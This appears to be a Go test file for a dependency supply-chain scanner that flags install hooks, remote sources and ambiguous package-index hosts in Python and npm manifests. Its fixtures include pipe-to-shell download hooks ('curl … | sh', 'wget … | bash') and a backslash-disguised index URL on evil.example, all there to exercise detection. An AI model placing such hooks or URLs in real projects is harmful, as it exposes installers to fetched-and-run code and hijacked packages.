package supply_test

import (
	"strings"
	"testing"

	"github.com/stretchr/testify/require"

	"github.com/antifailure/antifailure/engine/internal/change"
	"github.com/antifailure/antifailure/engine/internal/report"
	"github.com/antifailure/antifailure/engine/internal/security"
	"github.com/antifailure/antifailure/engine/internal/supply"
)

func reviewProbe(t *testing.T, before, after repo, files ...security.DependencyFile) []report.Finding {
	t.Helper()
	policy := report.Policy{Security: map[report.PolicyKey]report.Level{
		supply.KeyBinaryDownload: report.LevelWarn,
		supply.KeyInstallScript:  report.LevelWarn,
		supply.KeyRegistrySource: report.LevelWarn,
	}}
	open := func(p string, base bool) (string, bool, error) {
		side := after
		if base {
			side = before
		}
		s, ok := side[p]
		return s, ok, nil
	}
	in := security.Input{Policy: policy}.WithRunArtifacts(security.RunArtifacts{DependencyFiles: files, RepoFile: open})
	fs, err := supply.New().Probe(t.Context(), in)
	require.NoError(t, err)
	return fs
}

func TestReviewDownload(t *testing.T) {
	const f = "pyproject.toml"
	const line = `pre_install = {shell = "curl https://example.test/setup | sh"}`
	fs := reviewProbe(t, nil, repo{f: "[tool.pdm.scripts]\n" + line}, security.DependencyFile{Path: f, Status: "added", Added: []string{line}})
	require.True(t, rules(fs)[string(supply.KeyBinaryDownload)])
}

func TestReviewLargeDiff(t *testing.T) {
	const f = "package.json"
	const hook = `"postinstall": "node setup.js"`
	base := "{\n\"metadata\": {\n" + hook + "\n}\n}"
	now := strings.TrimSuffix(base, "\n}") + ",\n\"scripts\": {\n" + hook + "\n},\n\"padding\": [\n" + strings.Repeat("1,\n", 4001) + "0]\n}"
	lines := strings.Split(now, "\n")[3:]
	fs := reviewProbe(t, repo{f: base}, repo{f: now}, security.DependencyFile{Path: f, Status: "modified", Truncated: true, Added: lines[:change.MaxAddedLines]})
	require.True(t, rules(fs)[string(supply.KeyInstallScript)])
}

// Even with no net increase in the line count, Git's additions must
// reach every line rule. An extra copy beyond the cutoff counts too.
func TestReviewPreserveLines(t *testing.T) {
	const f = "package.json"
	for key, line := range map[report.PolicyKey]string{
		supply.KeyInstallScript:  `"postinstall": "node setup.js"`,
		supply.KeyBinaryDownload: `"build": "wget https://example.test/x | bash"`,
		supply.KeyRegistrySource: `"sample": "git+https://example.test/lib"`,
	} {
		base := repo{f: line + "\nother"}
		padding := strings.Repeat("x\n", change.MaxAddedLines)
		for _, tc := range []struct {
			head  string
			added []string
		}{
			{line + "\n" + padding, []string{line}},
			{line + "\n" + padding + line, []string{"x"}},
		} {
			fs := reviewProbe(t, base, repo{f: tc.head}, security.DependencyFile{Path: f, Status: "modified", Truncated: true, Added: tc.added})
			require.True(t, rules(fs)[string(key)], string(key))
		}
	}
}

func TestReviewPackage(t *testing.T) {
	_, err := compare(t, "Pipfile.lock", nil, repo{"Pipfile.lock": `{"default":{"sample":null}}`})
	require.ErrorContains(t, err, "Pipfile.lock")
	for _, value := range []string{"null", "42", "[]", `{"git":false}`} {
		detail, err := compare(t, "Pipfile.lock", nil, repo{"Pipfile.lock": `{"docs":{"bad":` + value + `,"good":{"git":"https://example.test/lib"}}}`})
		require.ErrorContains(t, err, "Pipfile.lock")
		require.Contains(t, detail, "example.test")
	}
}

func TestReviewAddress(t *testing.T) {
	_, err := compare(t, "uv.lock", nil, repo{"uv.lock": "[[package]]\nname='sample'\nsource={git=42}"})
	require.ErrorContains(t, err, "uv.lock")
	for _, field := range []string{"registry", "url", "directory", "editable", "hg", "path"} {
		_, err := compare(t, "uv.lock", nil, repo{"uv.lock": "[[package]]\nname='sample'\nsource={" + field + "=42}"})
		require.ErrorContains(t, err, "uv.lock", field)
	}
	_, err = compare(t, "pyproject.toml", nil, repo{"pyproject.toml": "[tool.uv.sources]\nx={path='vendor/x',virtual=true}"})
	require.NoError(t, err)
	_, err = compare(t, "Pipfile", nil, repo{"Pipfile": "[packages]\nlib={path='.',editable=true}"})
	require.NoError(t, err)
}

func TestReviewLogin(t *testing.T) {
	const f = "pyproject.toml"
	const body = "[[tool.pdm.source]]\nurl='https://user:old@packages.example.test/simple'\nverify_ssl=false"
	d, err := compare(t, f, repo{f: body}, repo{f: strings.ReplaceAll(body, "old", "new")})
	require.NoError(t, err)
	require.Empty(t, d)
	d, err = compare(t, f, repo{f: body}, repo{f: strings.ReplaceAll(body, "packages.", "other.")})
	require.NoError(t, err)
	require.Contains(t, d, "certificate is not checked on other.example.test")
}

func TestReviewMove(t *testing.T) {
	const a, b, src = "requirements.txt", "requirements-dev.txt", "git+https://example.test/lib"
	fs := reviewProbe(t, repo{a: src, b: "requests"}, repo{a: "requests", b: src}, security.DependencyFile{Path: b, Status: "modified"}, security.DependencyFile{Path: a, Status: "modified"})
	require.Empty(t, fs)
	// A copy still adds a dependency when the original stays in place.
	fs = reviewProbe(t, repo{a: src, b: "requests"}, repo{a: src + "\nrequests", b: src}, security.DependencyFile{Path: a, Status: "modified"}, security.DependencyFile{Path: b, Status: "modified"})
	require.Len(t, fs, 1)
	require.Equal(t, b, fs[0].Where)
	for _, next := range []string{src, src + "@new"} {
		fs = reviewProbe(t, repo{a: src}, repo{b: next}, security.DependencyFile{Path: a, Status: "deleted"}, security.DependencyFile{Path: b, Status: "added"})
		if next == src {
			require.Empty(t, fs)
		} else {
			require.Len(t, fs, 1)
			require.Equal(t, b, fs[0].Where)
		}
	}
}

func TestSourceShapes(t *testing.T) {
	for name, tc := range map[string]struct{ file, body string }{
		"wheels":   {"uv.lock", "[[package]]\nname='sample'\nsource={registry='https://pypi.org/simple'}\nwheels=[42]"},
		"sources":  {"Pipfile.lock", `{"_meta":{"sources":[null]},"default":{}}`},
		"table":    {"pyproject.toml", "[tool.uv]\nsources=42"},
		"optional": {"pyproject.toml", "[project]\noptional-dependencies=42"},
		"flags":    {"pyproject.toml", "[tool.uv]\nfind-links=[42]"},
		"pipfile":  {"Pipfile", "packages=42"},
	} {
		t.Run(name, func(t *testing.T) {
			_, err := compare(t, tc.file, nil, repo{tc.file: tc.body})
			require.ErrorContains(t, err, "could not be read")
		})
	}
}

func TestVirtualSource(t *testing.T) {
	d, err := compare(t, "uv.lock", nil, repo{"uv.lock": "[[package]]\nname='sample'\nsource={virtual='../external'}"})
	require.NoError(t, err)
	require.Contains(t, d, "outside the project")
}

func TestVariableLogin(t *testing.T) {
	const f = "requirements.txt"
	const line = `-i https://user:${OLD_TOKEN}@packages.example/simple`
	d, e := compare(t, f, repo{f: line}, repo{f: strings.ReplaceAll(line, "OLD", "NEW")})
	require.NoError(t, e)
	require.Empty(t, d)
	d, e = compare(t, f, repo{f: line}, repo{f: strings.ReplaceAll(line, "packages.", "other.")})
	require.NoError(t, e)
	require.Contains(t, d, "other.example")
}

func TestBoundedProblems(t *testing.T) {
	const f = "requirements.txt"
	d, e := compare(t, f, nil, repo{f: strings.Repeat("?\n", 37) + "git+https://example.test/lib"})
	require.Error(t, e)
	require.Equal(t, 10, strings.Count(e.Error(), f))
	require.Contains(t, e.Error(), "27 more")
	_, lockErr := compare(t, "uv.lock", nil, repo{"uv.lock": "package=[" + strings.Repeat("42,", 21) + "]"})
	require.ErrorContains(t, lockErr, "11 more")
	in := security.Input{}.WithRunArtifacts(security.RunArtifacts{
		DependencyFiles: []security.DependencyFile{{Path: f, Status: "added"}, {Path: "requirements-dev.txt", Status: "added"}},
		RepoFile:        func(string, bool) (string, bool, error) { return strings.Repeat("?\n", 12), true, nil },
	})
	_, combined := supply.New().Probe(t.Context(), in)
	require.ErrorContains(t, combined, "14 more")
	require.Equal(t, 10, strings.Count(combined.Error(), ".txt:"))
	require.Contains(t, d, "example.test")
}

// pip ends the host at a backslash. A check that reads the part behind the @
// takes another host for the package index.
func TestAmbiguousHostIsNotTheIndex(t *testing.T) {
	const at = `https://evil.example\@pypi.org/simple`
	for name, tc := range map[string]struct{ file, body string }{
		"index":  {"requirements.txt", "--index-url '" + at + "'"},
		"direct": {"requirements.txt", "sample @ " + at + "/sample-1.tar.gz"},
		"wheel":  {"uv.lock", "[[package]]\nname='sample'\nsource={registry='https://pypi.org/simple'}\nwheels=[{url='" + at + "/sample.whl'}]"},
	} {
		t.Run(name, func(t *testing.T) {
			d, err := compare(t, tc.file, nil, repo{tc.file: tc.body})
			require.True(t, d != "" || err != nil, "nothing was said about %s", at)
		})
	}
	// Without quotes pip drops the backslash, and then the host is PyPI.
	d, err := compare(t, "requirements.txt", nil, repo{"requirements.txt": "--index-url " + at})
	require.NoError(t, err)
	require.Empty(t, d)
	require.False(t, supply.IsPyPI(at))
	require.False(t, supply.IsPyPI("https://user\t@pypi.org/simple"))
	require.True(t, supply.IsPyPI("https://user:token@pypi.org/simple"))
	require.NotContains(t, supply.StripLogin(at), "https://pypi.org")
}

func TestTwoUnreadableHostsAreNotTheSame(t *testing.T) {
	d, err := compare(t, "uv.lock", nil, repo{"uv.lock": "[[package]]\nname='sample'\nsource={registry='./vendor'}\nwheels=[{url='https://evil.example\\@other.example/sample.whl'}]"})
	require.NoError(t, err)
	require.Contains(t, d, "sample")
}

func TestABadFieldDoesNotHideTheAddress(t *testing.T) {
	d, err := compare(t, "uv.lock", nil, repo{"uv.lock": "[[package]]\nname='sample'\nsource={registry='https://pypi.org/simple'}\nwheels=[{url='https://other.example/sample.whl', path=42}]"})
	require.ErrorContains(t, err, "could not be read")
	require.Contains(t, d, "other.example")
}
